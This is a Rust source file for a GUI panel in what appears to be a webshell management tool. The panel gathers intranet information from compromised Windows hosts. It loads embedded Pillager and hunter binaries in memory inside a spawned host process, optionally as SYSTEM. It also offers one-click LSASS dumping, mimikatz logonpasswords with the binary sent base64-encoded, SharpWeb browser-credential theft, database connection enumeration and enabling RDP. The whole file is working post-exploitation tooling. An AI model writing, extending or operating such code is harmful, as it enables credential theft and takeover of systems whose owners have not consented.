//! Intranet information gathering panel (Pillager / hunter) (cpui port).

use super::*;

const DOTNET_NETRECON_PLUGINS: &[(&str, &str, &str)] = &[
    ("ListMachineKey", "machinekey", "list"),
    ("SharpWeb", "sharpweb", "run"),
    ("PolicyProbe", "policyprobe", "probe"),
    ("EnumDatabaseConn", "enumdatabaseconn", "run"),
    ("Kingdee K3Cloud", "kingdee", "getdb"),
];

struct NetReconState {
    spawn_to: String,
    read_wait_ms: u32,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
    pending_label: String,
}

impl Default for NetReconState {
    fn default() -> Self {
        Self {
            spawn_to: DEFAULT_SHELLCODE_SPAWN_FILE.to_string(),
            read_wait_ms: 30000,
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
            pending_label: String::new(),
        }
    }
}

pub fn render_netrecon(ui: &mut Ui<'_>, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::NetRecon);
    let runtime_lower = state
        .find_shell(shell_id)
        .map(|s| format!("{:?}", s.runtime).to_ascii_lowercase())
        .unwrap_or_default();
    let family = ws_family::family_for_runtime(&runtime_lower);
    let is_dotnet = family.is_some_and(|f| {
        matches!(
            f.id,
            ws_family::FamilyId::CSharp | ws_family::FamilyId::NetCore
        )
    });

    let mut do_pillager = false;
    let mut do_hunter = false;
    let mut do_preset: Option<(&'static str, &'static str, &'static str, Value)> = None;
    let mut do_plugin: Option<(&'static str, &'static str, &'static str)> = None;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<NetReconState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            let label = st.pending_label.clone();
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_spawn_tool_console(&label, &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("内网信息获取调用失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }
    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }
    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<NetReconState>(shell_id);
        let loading = st.pending.is_some();
        ui.row()
            .fill()
            .items_center()
            .px(10)
            .gap(6)
            .children(|ui| {
                ui.text("内网信息获取")
                    .mono()
                    .text_sm()
                    .text_color(palette.text_primary);
                components::status_badge(ui, "Pillager / hunter", BadgeTone::Accent);
                ui.spacer();
                if loading {
                    if ui.button("取消").outline().small().clicked() {
                        do_cancel = true;
                    }
                    ui.spinner().size(12);
                }
            });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<NetReconState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前内网信息获取请求");
    }

    {
        let st = state
            .workbench_store
            .get_or_default::<NetReconState>(shell_id);
        plugin_form_strip(ui, &palette, |ui| {
            let loading = st.pending.is_some();
            ui.row().w_fill().items_center().gap(6).children(|ui| {
                form_label(ui, &palette, "方法:");
                if ui
                    .button("获取信息方法1 · Pillager")
                    .ghost()
                    .small()
                    .disabled(loading)
                    .clicked()
                {
                    do_pillager = true;
                }
                if ui
                    .button("获取信息方法2 · hunter (all)")
                    .ghost()
                    .small()
                    .disabled(loading)
                    .clicked()
                {
                    do_hunter = true;
                }
            });
            if is_dotnet {
                ui.row().w_fill().items_center().gap(4).children(|ui| {
                    form_label(ui, &palette, "C# 专属插件:");
                    for (label, module, method) in DOTNET_NETRECON_PLUGINS {
                        if let Some(fam) = family {
                            if !fam.supports_module(module) {
                                continue;
                            }
                        }
                        if ui
                            .button(*label)
                            .ghost()
                            .small()
                            .disabled(loading)
                            .tooltip(format!("{module}.{method}"))
                            .clicked()
                        {
                            do_plugin = Some((*label, *module, *method));
                        }
                    }
                });
                ui.row().w_fill().items_center().gap(4).children(|ui| {
                    form_label(ui, &palette, "C# 预设:");
                    let presets: [(&'static str, &'static str, &'static str); 4] = [
                        ("RDP 状态", "presets", "rdp_query"),
                        ("开启 RDP", "presets", "open_rdp"),
                        ("LSASS 转储", "presets", "lsass_dump"),
                        ("Hash 提取", "mimikatz", "logonpasswords"),
                    ];
                    for (label, module, method) in presets {
                        if ui
                            .button(label)
                            .ghost()
                            .small()
                            .disabled(loading)
                            .tooltip(format!("{module}.{method}"))
                            .clicked()
                        {
                            let args = match method {
                                "open_rdp" => json!({ "port": 3389 }),
                                "logonpasswords" => json!({
                                    "mimikatzBase64": base64::engine::general_purpose::STANDARD
                                        .encode(WS_MIMIKATZ_BYTES),
                                    "readWaitTime": 45000,
                                }),
                                _ => json!({}),
                            };
                            do_preset = Some((label, module, method, args));
                        }
                    }
                });
            }
            ui.row().w_fill().items_center().gap(6).children(|ui| {
                form_label(ui, &palette, "宿主进程:");
                form_input(ui, &mut st.spawn_to, 300.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                form_label(ui, &palette, "等待(ms):");
                ui.number_input(&mut st.read_wait_ms, 1000..=MAX_SHELLCODE_WAIT_MS)
                    .w(90.0)
                    .small();
            });
            ui.text(
                "说明: “内网信息获取”两个内置方法——方法1 运行内置 Pillager.exe 收集凭据/信息；方法2 运行内置 hunter.exe all 全面采集内网信息。通过 Shellcode 模块 .NET 内存加载执行（spawn 宿主进程），需要 Windows x64 目标；若“全局 SYSTEM 上下文”已启用，宿主进程会以 SYSTEM 启动。",
            )
            .text_sm()
            .text_color(palette.text_muted);
        });
    }

    let console_h = (ui.window_size().1 - 300.0).clamp(180.0, 520.0);
    ui.column().fill().px(10).py(8).children(|ui| {
        let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
            let st = state
                .workbench_store
                .get_or_default::<NetReconState>(shell_id);
            (
                st.pending.is_some(),
                st.last_task_id.clone(),
                st.last_elapsed_ms,
                st.last_meta.clone(),
                std::mem::take(&mut st.console),
                std::mem::take(&mut st.output),
                st.show_raw,
                st.error.take(),
            )
        };
        render_console_pane(
            ui,
            &palette,
            state,
            &format!("netrecon_out_{shell_id}"),
            loading,
            tid.as_deref(),
            elapsed,
            meta.as_deref(),
            console_h,
            &mut console,
            &mut raw,
            &mut show_raw,
            &mut err,
        );
        let st = state
            .workbench_store
            .get_or_default::<NetReconState>(shell_id);
        st.console = console;
        st.output = raw;
        st.show_raw = show_raw;
        st.error = err;
    });

    if do_pillager || do_hunter {
        let st = state
            .workbench_store
            .get_or_default::<NetReconState>(shell_id);
        if st.pending.is_none() {
            let (label, bytes, cmdline) = if do_pillager {
                ("信息获取方法1 · Pillager", PILLAGER_BYTES, "")
            } else {
                ("信息获取方法2 · hunter", HUNTER_BYTES, "all")
            };
            let args =
                spawn_assembly_args(bytes, cmdline, st.spawn_to.trim(), st.read_wait_ms, true);
            st.error = None;
            st.pending_label = label.to_string();
            st.last_meta = Some(label.to_string());
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "shellcode",
                build_module_params("run", args),
            ));
        }
    }
    if let Some((label, module, method)) = do_plugin {
        let st = state
            .workbench_store
            .get_or_default::<NetReconState>(shell_id);
        if st.pending.is_none() {
            st.error = None;
            st.pending_label = label.to_string();
            st.last_meta = Some(format!("{module}.{method}"));
            st.started_at = Some(Instant::now());
            let mut args = json!({});
            if module == "sharpweb" {
                args["sharpwebBase64"] =
                    Value::String(base64::engine::general_purpose::STANDARD.encode(SHARPWEB_BYTES));
                args["hostBase64"] = Value::String(
                    base64::engine::general_purpose::STANDARD.encode(SHARPWEB_HOST_BYTES),
                );
            }
            st.pending =
                Some(backend.invoke_module(shell_id, module, build_module_params(method, args)));
        }
    }
    if let Some((label, module, method, args)) = do_preset {
        let st = state
            .workbench_store
            .get_or_default::<NetReconState>(shell_id);
        if st.pending.is_none() {
            st.error = None;
            st.pending_label = label.to_string();
            st.last_meta = Some(format!("{module}.{method}"));
            st.started_at = Some(Instant::now());
            st.pending =
                Some(backend.invoke_module(shell_id, module, build_module_params(method, args)));
        }
    }
}
